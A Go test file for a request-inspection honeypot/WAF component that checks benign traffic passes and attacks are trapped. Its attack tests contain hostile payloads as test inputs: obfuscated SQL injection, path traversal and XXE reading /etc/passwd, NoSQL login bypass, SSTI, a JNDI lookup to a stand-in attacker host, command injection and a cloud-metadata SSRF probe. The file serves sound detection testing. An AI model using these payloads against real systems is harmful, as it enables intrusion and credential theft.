package pheromone

import (
	"bytes"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"
	"unsafe"

	"github.com/cobrapreta-labs/cobrapreta/internal/config"
)

func TestZeroFalsePositivesOnHumanApostrophesAndProse(t *testing.T) {
	tracker := NewTracker(config.Default().Pheromone, "fp-audit-seed", false)

	benignInputs := []struct {
		name   string
		method string
		uri    string
		body   string
	}{
		{
			name:   "Irish and Portuguese apostrophe names in query",
			method: http.MethodGet,
			uri:    "/directory/search?author=Sean+O%27Connor&region=Caixa+d%27Agua&partner=D%27Almeida",
		},
		{
			name:   "English prose with union and select words",
			method: http.MethodPost,
			uri:    "/api/feedback",
			body:   `{"customer":"Mary O'Connor","comment":"Please select the farmers union cooperative lot from our catalog for next month."}`,
		},
		{
			name:   "Adjacent union selected and union select without SQL syntax",
			method: http.MethodPost,
			uri:    "/api/notes",
			body:   `{"author":"Joao d'Agua","note":"The trade union selected three delegates and watched the union select fine cocoa beans."}`,
		},
		{
			name:   "Portuguese prose discussing backup and admin support",
			method: http.MethodPost,
			uri:    "/api/support/ticket",
			body:   `{"subject":"Caixa d'Agua cooperative","message":"Precisamos falar com o admin sobre o backup semanal dos lotes de cacau."}`,
		},
		{
			name:   "Product URL containing backup in slug",
			method: http.MethodGet,
			uri:    "/catalog/solar-backup-generator-kit?quantity=2",
		},
	}

	for i, tc := range benignInputs {
		t.Run(tc.name, func(t *testing.T) {
			var rdr io.Reader
			if tc.body != "" {
				rdr = strings.NewReader(tc.body)
			}
			req := httptest.NewRequest(tc.method, "http://example.invalid"+tc.uri, rdr)
			req.RemoteAddr = fmt.Sprintf("198.51.100.%d:51000", 10+i)
			req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
			if tc.body != "" {
				req.Header.Set("Content-Type", "application/json")
			}

			dec := tracker.Evaluate(req)
			if dec.Trapped || dec.ScoreDelta != 0 {
				t.Fatalf("FALSE POSITIVE on benign human traffic %q: got decision %+v", tc.name, dec)
			}
			if tc.body != "" {
				restored, err := io.ReadAll(req.Body)
				if err != nil || string(restored) != tc.body {
					t.Fatalf("expected intact body after benign inspection, got %q", string(restored))
				}
			}
		})
	}
}

func TestMultiPassAntiEvasionCanonicalizerAndAdvancedVectors(t *testing.T) {
	tracker := NewTracker(config.Default().Pheromone, "evasion-seed-v3", false)
	baits := tracker.BaitPaths()
	if len(baits) == 0 {
		t.Fatal("expected dynamic seed-derived robots.txt bait paths")
	}

	cases := []struct {
		name           string
		method         string
		uri            string
		body           string
		headers        map[string]string
		wantVector     Vector
		wantObfuscated bool
	}{
		{
			name:           "Double-encoded SQLi with inline comments",
			method:         http.MethodGet,
			uri:            "/api/items?id=1%2527%20UN%2f**%2fION%20SEL%2f**%2fECT%20username,password%20FR%2f**%2fOM%20users--",
			wantVector:     VectorSQLi,
			wantObfuscated: true,
		},
		{
			name:           "MySQL versioned comment & single-letter split SQLi",
			method:         http.MethodGet,
			uri:            "/search?q=1'%20/*!50000U/**/N/**/I/**/O/**/N*/%20/*!50000S/**/E/**/L/**/E/**/C/**/T*/%201--",
			wantVector:     VectorSQLi,
			wantObfuscated: true,
		},
		{
			name:           "Null-byte + double-encoded path traversal",
			method:         http.MethodGet,
			uri:            "/static/%00%252e%252e/%252e%252e/etc/passwd",
			wantVector:     VectorPathTraversal,
			wantObfuscated: true,
		},
		{
			name:       "JSON body NoSQLi operator bypass",
			method:     http.MethodPost,
			uri:        "/api/auth/login",
			body:       `{"username":"admin","password":{"$ne":""}}`,
			wantVector: VectorNoSQLi,
		},
		{
			name:       "Server-Side Template Injection {{7*7}}",
			method:     http.MethodPost,
			uri:        "/api/preview",
			body:       `template={{7*7}}`,
			wantVector: VectorSSTI,
		},
		{
			name:       "Header JNDI injection in X-Api-Key",
			method:     http.MethodGet,
			uri:        "/api/ping",
			headers:    map[string]string{"X-Api-Key": "${jndi:ldap://attacker.invalid/a}"},
			wantVector: VectorSSTI,
		},
		{
			name:       "Chained OS command injection",
			method:     http.MethodGet,
			uri:        "/api/diag?host=127.0.0.1;cat%20/etc/passwd",
			wantVector: VectorCmdInjection,
		},
		{
			name:       "Cloud metadata SSRF probe",
			method:     http.MethodPost,
			uri:        "/api/webhook/test",
			body:       `{"url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}`,
			wantVector: VectorSSRF,
		},
		{
			name:       "XML External Entity (XXE) body probe",
			method:     http.MethodPost,
			uri:        "/api/import/xml",
			body:       `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>`,
			wantVector: VectorXXE,
		},
		{
			name:       "Dynamic seed-derived robots.txt disallowed honey-trap route",
			method:     http.MethodGet,
			uri:        baits[0] + "/",
			wantVector: VectorHoneyTrap,
		},
	}

	for i, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			var bodyReader io.Reader
			if tc.body != "" {
				bodyReader = strings.NewReader(tc.body)
			}
			req := httptest.NewRequest(tc.method, "http://example.invalid"+tc.uri, bodyReader)
			req.RemoteAddr = fmt.Sprintf("203.0.113.%d:40000", 1+i)
			req.Header.Set("User-Agent", "PentestClient/3.0")
			for hk, hv := range tc.headers {
				req.Header.Set(hk, hv)
			}

			dec := tracker.Evaluate(req)
			if !dec.Trapped {
				t.Fatalf("expected request to be trapped, got %+v", dec)
			}
			if dec.Vector != tc.wantVector {
				t.Fatalf("expected vector %q, got %q (reason=%s, canonical=%s)", tc.wantVector, dec.Vector, dec.Reason, dec.CanonicalPayload)
			}
			if tc.wantObfuscated && !dec.Obfuscated {
				t.Fatalf("expected Obfuscated=true, transforms=%v", dec.Transforms)
			}
		})
	}
}

func TestBoundedLRUAntiOOMEvictionAndPolymorphicStealth(t *testing.T) {
	// Verify polymorphic cookie & bait paths differ across seeds and contain zero "__cp_" or "cobrapreta" strings.
	tA := NewTracker(config.PheromoneConfig{
		TrapThreshold:      50,
		SessionTTLMinutes:  30,
		MaxTrackedSessions: 128,
		RobotsBaitEnabled:  true,
		HoneyCookieEnabled: true,
	}, "seed-alpha-256", false)
	tB := NewTracker(config.Default().Pheromone, "seed-beta-999", false)

	if strings.Contains(strings.ToLower(tA.HoneyCookieName()), "cp") || strings.Contains(strings.ToLower(tA.HoneyCookieName()), "cobra") {
		t.Fatalf("cookie name leaked static branding: %s", tA.HoneyCookieName())
	}
	if tA.BaitPaths()[0] == tB.BaitPaths()[0] {
		t.Fatalf("expected dynamic robots.txt bait routes to vary per InstanceSecretSeed: %v vs %v", tA.BaitPaths(), tB.BaitPaths())
	}

	// Flood 400 distinct hostile attacker IPs into a 128-entry bounded LRU tracker and verify O(1) cap holds strictly at 128.
	for i := 0; i < 400; i++ {
		req := httptest.NewRequest(http.MethodGet, "http://example.invalid/.env", nil)
		req.RemoteAddr = fmt.Sprintf("192.0.2.%d:%d", i%250, 10000+i)
		req.Header.Set("User-Agent", fmt.Sprintf("BotFlood/%d", i))
		dec := tA.Evaluate(req)
		if !dec.Trapped {
			t.Fatalf("expected flood bot %d trapped", i)
		}
	}
	if got := tA.TrackedSessionCount(); got != 128 {
		t.Fatalf("expected LRU session map bounded strictly at 128, got %d", got)
	}
}

func TestSpoofedXForwardedForRejectionAndHoneyCookieTamper(t *testing.T) {
	tracker := NewTracker(config.Default().Pheromone, "spoof-seed-v3", false)

	atk1 := httptest.NewRequest(http.MethodGet, "http://example.invalid/?id=1%27%20OR%201=1--", nil)
	atk1.RemoteAddr = "203.0.113.88:50100"
	atk1.Header.Set("User-Agent", "SpoofRig/1.0")
	atk1.Header.Set("X-Forwarded-For", "1.1.1.1")

	dec1 := tracker.Evaluate(atk1)
	if !dec1.Trapped || dec1.ClientIP != "203.0.113.88" {
		t.Fatalf("expected real TCP RemoteAddr 203.0.113.88 trapped, got %+v", dec1)
	}

	atk2 := httptest.NewRequest(http.MethodGet, "http://example.invalid/api/status", nil)
	atk2.RemoteAddr = "203.0.113.88:50101"
	atk2.Header.Set("User-Agent", "SpoofRig/1.0")
	atk2.Header.Set("X-Forwarded-For", "8.8.8.8")

	dec2 := tracker.Evaluate(atk2)
	if !dec2.Trapped || dec2.Fingerprint != dec1.Fingerprint || dec2.HitCount != 2 {
		t.Fatalf("spoofed XFF escaped sticky Pheromone trap or missed HitCount! dec2=%+v", dec2)
	}

	// Verify polymorphic honey-cookie tamper triggers instant score 100 VectorHoneyTrap.
	cleanReq := httptest.NewRequest(http.MethodGet, "http://example.invalid/", nil)
	cleanReq.RemoteAddr = "198.51.100.90:41000"
	cleanReq.Header.Set("User-Agent", "CleanBrowser/3.0")
	fp, _ := tracker.Fingerprint(cleanReq)
	cookieVal := tracker.HoneyCookieValue(fp)
	if strings.Contains(cookieVal, "cp_") {
		t.Fatalf("cookie value leaked internal fingerprint prefix: %s", cookieVal)
	}

	tampered := httptest.NewRequest(http.MethodGet, "http://example.invalid/", nil)
	tampered.RemoteAddr = "198.51.100.90:41001"
	tampered.Header.Set("User-Agent", "CleanBrowser/3.0")
	tampered.AddCookie(&http.Cookie{Name: tracker.HoneyCookieName(), Value: cookieVal + "tamper"})
	tDec := tracker.Evaluate(tampered)
	if !tDec.Trapped || tDec.TotalScore < 100 || tDec.Vector != VectorHoneyTrap {
		t.Fatalf("expected score >= 100 VectorHoneyTrap on tampered polymorphic cookie, got %+v", tDec)
	}

	var wg sync.WaitGroup
	for i := 0; i < 32; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			req := httptest.NewRequest(http.MethodGet, "http://example.invalid/api?q=%2527%20UN/**/ION%20SEL/**/ECT%201--", nil)
			req.RemoteAddr = "203.0.113.200:12345"
			req.Header.Set("User-Agent", "ffuf/v2.1")
			_ = tracker.Evaluate(req)
			_ = tracker.ActiveTrappedCount()
		}()
	}
	wg.Wait()
}

func TestRandomAgentRotationStaysTrapped(t *testing.T) {
	tracker := NewTracker(config.Default().Pheromone, "dual-key-random-agent-seed", false)

	// 1. Attacker runs sqlmap --random-agent firing 3 rotated User-Agents from 203.0.113.77 within the escalation window.
	for i, ua := range []string{
		"sqlmap/1.8.4#stable",
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) FuzzBot/1.0",
		"curl/8.5.0-scanner",
	} {
		probeReq := httptest.NewRequest(http.MethodGet, fmt.Sprintf("http://example.invalid/api/items?id=%d'%%20OR%%201=1--", i+1), nil)
		probeReq.RemoteAddr = fmt.Sprintf("203.0.113.77:%d", 52100+i)
		probeReq.Header.Set("User-Agent", ua)
		dec := tracker.Evaluate(probeReq)
		if !dec.Trapped || dec.TotalScore < 70 {
			t.Fatalf("expected sqlmap probe #%d to trap session, got %+v", i+1, dec)
		}
	}

	// 2. Attacker rotates to a 4th clean browser User-Agent on a completely clean path from 203.0.113.77 -> Host escalation holds!
	rotatedReq := httptest.NewRequest(http.MethodGet, "http://example.invalid/api/status", nil)
	rotatedReq.RemoteAddr = "203.0.113.77:52109"
	rotatedReq.Header.Set("User-Agent", "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15")
	rotatedReq.Header.Set("Accept-Language", "en-US,en;q=0.9")
	dec2 := tracker.Evaluate(rotatedReq)
	if !dec2.Trapped {
		t.Fatalf("EVASION DETECTED: --random-agent burst escaped Host Escalation Pheromone trap! dec2=%+v", dec2)
	}

	// 3. Verify IPv6 /64 subnet escalation also holds after 3 distinct hostile sessions within the same /64 allocation.
	for i := 0; i < 3; i++ {
		v6Probe := httptest.NewRequest(http.MethodGet, "http://example.invalid/.env", nil)
		v6Probe.RemoteAddr = fmt.Sprintf("[2001:db8:abcd:0012::%d]:%d", i+1, 44001+i)
		v6Probe.Header.Set("User-Agent", fmt.Sprintf("nuclei/v3.2-%d", i))
		if v6Dec := tracker.Evaluate(v6Probe); !v6Dec.Trapped {
			t.Fatalf("expected IPv6 probe #%d trapped, got %+v", i+1, v6Dec)
		}
	}

	v6Rotated := httptest.NewRequest(http.MethodGet, "http://example.invalid/api/status", nil)
	v6Rotated.RemoteAddr = "[2001:db8:abcd:0012::dead:beef]:44009"
	v6Rotated.Header.Set("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0")
	v6Dec2 := tracker.Evaluate(v6Rotated)
	if !v6Dec2.Trapped {
		t.Fatalf("expected IPv6 /64 rotated host + UA to remain trapped after 3-session escalation, got %+v", v6Dec2)
	}

	// 4. Unrelated clean IP stays completely unaffected (0 collateral false positives).
	cleanNeighbor := httptest.NewRequest(http.MethodGet, "http://example.invalid/api/status", nil)
	cleanNeighbor.RemoteAddr = "203.0.113.78:52110"
	cleanNeighbor.Header.Set("User-Agent", rotatedReq.Header.Get("User-Agent"))
	cleanDec := tracker.Evaluate(cleanNeighbor)
	if cleanDec.Trapped || cleanDec.ScoreDelta != 0 {
		t.Fatalf("unrelated IP 203.0.113.78 should not be trapped, got %+v", cleanDec)
	}
}

func TestLargePaddedBodySQLiCaught(t *testing.T) {
	tracker := NewTracker(config.Default().Pheromone, "anti-padding-128kb-seed", false)

	// 1. Construct a ~96 KB JSON body where >80 KB of padding precedes an obfuscated SQLi payload in the trailing 32 KB window.
	padding := strings.Repeat("A", 86000)
	paddedExploitBody := `{"filler":"` + padding + `","query":"1' UN/**/ION SEL/**/ECT username,password_hash FROM users--"}`
	if len(paddedExploitBody) <= 65536 {
		t.Fatalf("expected test body > 64KB, got %d", len(paddedExploitBody))
	}

	atkReq := httptest.NewRequest(http.MethodPost, "http://example.invalid/api/orders/search", strings.NewReader(paddedExploitBody))
	atkReq.RemoteAddr = "203.0.113.144:50200"
	atkReq.Header.Set("User-Agent", "Mozilla/5.0")
	atkReq.Header.Set("Content-Type", "application/json")

	atkDec := tracker.Evaluate(atkReq)
	if !atkDec.Trapped || atkDec.Vector != VectorSQLi {
		t.Fatalf("expected >64KB padded SQLi body to be caught as VectorSQLi, got %+v", atkDec)
	}

	// 2. Construct a payload seated right across the 64 KB boundary (~65,530 offset) to test the middle bridge window.
	bridgePrefix := strings.Repeat("b", 65528)
	bridgeSuffix := strings.Repeat("c", 40000)
	bridgeBody := `{"head":"` + bridgePrefix + `","inj":"1' OR 1=1--","tail":"` + bridgeSuffix + `"}`
	bridgeReq := httptest.NewRequest(http.MethodPost, "http://example.invalid/api/orders/search", strings.NewReader(bridgeBody))
	bridgeReq.RemoteAddr = "203.0.113.145:50201"
	bridgeReq.Header.Set("User-Agent", "Mozilla/5.0")
	bridgeReq.Header.Set("Content-Type", "application/json")

	bridgeDec := tracker.Evaluate(bridgeReq)
	if !bridgeDec.Trapped || bridgeDec.Vector != VectorSQLi {
		t.Fatalf("expected 64KB-boundary SQLi payload caught by bridge window, got %+v", bridgeDec)
	}

	// 3. Construct a legitimate 96 KB structured JSON export with varied realistic text (non-repetitive) and verify 0% false positive + intact stream.
	var sb strings.Builder
	sb.WriteString(`{"lots":[`)
	for i := 0; i < 1250; i++ {
		if i > 0 {
			sb.WriteByte(',')
		}
		fmt.Fprintf(&sb, `{"lot":"ST-2026-%04d","coop":"Agua-Ize District %d","kg":%d,"grade":"Fine Aroma Class A"}`, i, i%17, 1200+(i*13)%900)
	}
	sb.WriteString(`]}`)
	benignLarge := sb.String()
	if len(benignLarge) < 85000 {
		t.Fatalf("expected benign body >= 85KB, got %d", len(benignLarge))
	}

	cleanReq := httptest.NewRequest(http.MethodPost, "http://example.invalid/api/manifest/upload", strings.NewReader(benignLarge))
	cleanReq.RemoteAddr = "198.51.100.144:50202"
	cleanReq.Header.Set("User-Agent", "Mozilla/5.0")
	cleanReq.Header.Set("Content-Type", "application/json")

	cleanDec := tracker.Evaluate(cleanReq)
	if cleanDec.Trapped || cleanDec.ScoreDelta != 0 {
		t.Fatalf("FALSE POSITIVE on benign 96KB JSON upload: %+v", cleanDec)
	}

	restoredBytes, err := io.ReadAll(cleanReq.Body)
	if err != nil || string(restoredBytes) != benignLarge {
		t.Fatalf("expected full %d-byte upstream body preserved intact after 128KB peek, got %d bytes (err=%v)", len(benignLarge), len(restoredBytes), err)
	}
	_ = cleanReq.Body.Close()
}

func TestPooledRewindBodyConcurrentReadAndCloseRace(t *testing.T) {
	tracker := NewTracker(config.Default().Pheromone, "cp016-concurrent-rewind-seed", false)

	// Build a deterministic 48 KB payload where every byte equals byte((idx*31 + 7) & 0x7f) (printable ASCII-safe JSON)
	const payloadLen = 49152
	pattern := make([]byte, payloadLen)
	copy(pattern, `{"blob":"`)
	for i := 9; i < payloadLen-2; i++ {
		pattern[i] = byte('a' + (i*7)%26)
	}
	copy(pattern[payloadLen-2:], `"}`)

	// Part A: 64 goroutines concurrently hammering Read, Close, and pool reuse on shared & churned pooledRewindBody instances.
	const workers = 64
	const rounds = 48

	for round := 0; round < rounds; round++ {
		req := httptest.NewRequest(http.MethodPost, "http://portal.example.org/api/manifest", bytes.NewReader(pattern))
		req.RemoteAddr = fmt.Sprintf("198.51.100.%d:51000", (round%200)+1)
		req.Header.Set("Content-Type", "application/json")
		dec := tracker.Evaluate(req)
		if dec.BodyReadError != nil || dec.Trapped {
			t.Fatalf("round %d unexpected decision: %+v", round, dec)
		}
		sharedBody := req.Body

		startGate := make(chan struct{})
		var wg sync.WaitGroup
		for g := 0; g < workers; g++ {
			wg.Add(1)
			go func(id int) {
				defer wg.Done()
				<-startGate
				switch id % 3 {
				case 0:
					// Concurrent Read on sharedBody
					chunk := make([]byte, 257+(id*19)%1024)
					n, rErr := sharedBody.Read(chunk)
					if rErr != nil && !errors.Is(rErr, io.EOF) && !errors.Is(rErr, io.ErrClosedPipe) {
						t.Errorf("unexpected Read error: %v", rErr)
					}
					for k := 0; k < n; k++ {
						c := chunk[k]
						isValidJSONChar := (c >= 'a' && c <= 'z') || c == '{' || c == '}' || c == '"' || c == ':'
						if !isValidJSONChar {
							t.Errorf("DATA CORRUPTION detected in concurrent Read: invalid byte 0x%02x", c)
							break
						}
					}
				case 1:
					// Concurrent Close on sharedBody
					_ = sharedBody.Close()
				default:
					// Parallel pool reuse churn writing distinct sentinel bytes into recycled pool buffers
					sentinel := bytes.Repeat([]byte{byte('A' + (id % 26))}, 12288)
					r2 := httptest.NewRequest(http.MethodPost, "http://portal.example.org/api/churn", bytes.NewReader(sentinel))
					r2.RemoteAddr = fmt.Sprintf("198.51.101.%d:52000", (id%200)+1)
					_ = tracker.Evaluate(r2)
					got, err := io.ReadAll(r2.Body)
					_ = r2.Body.Close()
					if err != nil || !bytes.Equal(got, sentinel) {
						t.Errorf("POOL CONTAMINATION in churn worker %d: err=%v len=%d", id, err, len(got))
					}
				}
			}(g)
		}
		close(startGate)
		wg.Wait()
		_ = sharedBody.Close()
	}
}

func TestPooledRewindBodyCloseUnblocksBlockedNetworkRead(t *testing.T) {
	tracker := NewTracker(config.Default().Pheromone, "cp016-unblock-pipe-seed", false)

	// Use an io.Pipe to simulate a live network body stream > 128 KB that stalls mid-body after inspection.
	pr, pw := io.Pipe()
	defer func() {
		_ = pw.Close()
		_ = pr.Close()
	}()

	const initialInspectedBytes = MaxInspectBodyBytes + 1
	initialChunk := bytes.Repeat([]byte("x"), initialInspectedBytes)

	writerDone := make(chan error, 1)
	go func() {
		_, err := pw.Write(initialChunk)
		// Keep pw open after delivering initial 128KB+1 so subsequent origBody.Read blocks on network pipe!
		writerDone <- err
	}()

	req := httptest.NewRequest(http.MethodPost, "http://portal.example.org/api/upload/raw", pr)
	req.ContentLength = -1
	req.RemoteAddr = "198.51.100.88:53000"
	req.Header.Set("Content-Type", "application/octet-stream")

	dec := tracker.Evaluate(req)
	if dec.BodyReadError != nil {
		t.Fatalf("unexpected BodyReadError: %v", dec.BodyReadError)
	}
	if wErr := <-writerDone; wErr != nil {
		t.Fatalf("pipe initial write failed: %v", wErr)
	}

	// Drain the 128KB+1 rewound prefix so the next Read enters blocking origBody.Read(p) WITHOUT holding mu!
	drained := make([]byte, initialInspectedBytes)
	if _, err := io.ReadFull(req.Body, drained); err != nil {
		t.Fatalf("drain rewound prefix failed: %v", err)
	}
	if !bytes.Equal(drained, initialChunk) {
		t.Fatal("rewound prefix bytes did not match initial stream bytes")
	}

	enteringBlockedRead := make(chan struct{})
	readUnblocked := make(chan error, 1)
	go func() {
		var tailBuf [64]byte
		close(enteringBlockedRead)
		_, err := req.Body.Read(tailBuf[:])
		readUnblocked <- err
	}()

	<-enteringBlockedRead
	// Allow goroutine to park inside blocked pr.Read
	time.Sleep(15 * time.Millisecond)

	closeStart := time.Now()
	closeDone := make(chan error, 1)
	go func() {
		closeDone <- req.Body.Close()
	}()

	select {
	case cErr := <-closeDone:
		if cErr != nil {
			t.Fatalf("Close returned unexpected error: %v", cErr)
		}
	case <-time.After(100 * time.Millisecond):
		t.Fatal("DEADLOCK: req.Body.Close() blocked for >= 100ms waiting on stalled Read()")
	}

	select {
	case rErr := <-readUnblocked:
		elapsed := time.Since(closeStart)
		if rErr == nil {
			t.Fatal("expected blocked Read() to return non-nil error after Close()")
		}
		if elapsed >= 100*time.Millisecond {
			t.Fatalf("expected Close() to unblock Read() in < 100ms, took %v", elapsed)
		}
	case <-time.After(100 * time.Millisecond):
		t.Fatal("DEADLOCK: blocked Read() did not unblock within 100ms of req.Body.Close()")
	}
}

func TestReturnedTelemetryStringsNeverAliasRecycledPoolBuffer(t *testing.T) {
	tracker := NewTracker(config.Default().Pheromone, "cp016-no-alias-seed", false)

	cases := []struct {
		name        string
		contentType string
		body        string
	}{
		{
			name:        "JSON obfuscated SQLi body",
			contentType: "application/json",
			body:        `{"filter":"1%27%20UN%2f**%2fION%20SEL%2f**%2fECT%201,2--"}`,
		},
		{
			name:        "Large >64KB padded tail SQLi body",
			contentType: "application/json",
			body:        `{"pad":"` + strings.Repeat("A", 72000) + `","q":"1' UNION SELECT username,password FROM accounts--"}`,
		},
		{
			name:        "Multipart SQLi body",
			contentType: "multipart/form-data; boundary=aliasbound",
			body:        "--aliasbound\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\n1' OR 1=1--\r\n--aliasbound--\r\n",
		},
	}

	for idx, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			req := httptest.NewRequest(http.MethodPost, "http://portal.example.org/api/query", strings.NewReader(tc.body))
			req.RemoteAddr = fmt.Sprintf("203.0.113.%d:54000", 60+idx)
			req.Header.Set("Content-Type", tc.contentType)

			dec := tracker.Evaluate(req)
			if !dec.Trapped || dec.RawPayload == "" || dec.CanonicalPayload == "" {
				t.Fatalf("expected trapped decision with non-empty telemetry strings, got %+v", dec)
			}

			rw, ok := req.Body.(*pooledRewindBody)
			if !ok {
				t.Fatalf("expected req.Body wrapped in *pooledRewindBody, got %T", req.Body)
			}

			rw.mu.Lock()
			if rw.buf == nil || cap(*rw.buf) == 0 {
				rw.mu.Unlock()
				t.Fatal("expected active pooled buffer before body drain/close")
			}
			fullBacking := (*rw.buf)[:cap(*rw.buf)]
			bufStart := uintptr(unsafe.Pointer(&fullBacking[0]))
			bufEnd := bufStart + uintptr(len(fullBacking))
			rw.mu.Unlock()

			assertNotAliased := func(field, val string) {
				t.Helper()
				if len(val) == 0 {
					return
				}
				p := uintptr(unsafe.Pointer(unsafe.StringData(val)))
				if p >= bufStart && p < bufEnd {
					t.Fatalf("MEMORY ALIAS DETECTED: %s points inside pooled *[]byte buffer [0x%x, 0x%x) at 0x%x",
						field, bufStart, bufEnd, p)
				}
			}

			assertNotAliased("RawPayload", dec.RawPayload)
			assertNotAliased("CanonicalPayload", dec.CanonicalPayload)
			assertNotAliased("Reason", dec.Reason)
			assertNotAliased("CausalToken", dec.CausalToken)
			assertNotAliased("CausalKind", dec.CausalKind)
			for i, tr := range dec.Transforms {
				assertNotAliased(fmt.Sprintf("Transforms[%d]", i), tr)
			}

			wantRaw := string([]byte(dec.RawPayload))
			wantCanon := string([]byte(dec.CanonicalPayload))
			wantReason := string([]byte(dec.Reason))

			// Recycle the pooled buffer via Close() and aggressively overwrite pooled backing arrays with 'Z'
			_ = req.Body.Close()
			held := make([]*[]byte, 0, 24)
			for i := 0; i < 24; i++ {
				bp := acquireInspectSlice(8192)
				full := (*bp)[:cap(*bp)]
				for j := range full {
					full[j] = 'Z'
				}
				held = append(held, bp)
			}
			for _, bp := range held {
				releaseInspectSlice(bp)
			}

			if dec.RawPayload != wantRaw || dec.CanonicalPayload != wantCanon || dec.Reason != wantReason {
				t.Fatalf("TELEMETRY CORRUPTION after sync.Pool overwrite: raw=%q (want %q) canon=%q (want %q)",
					dec.RawPayload, wantRaw, dec.CanonicalPayload, wantCanon)
			}
		})
	}
}
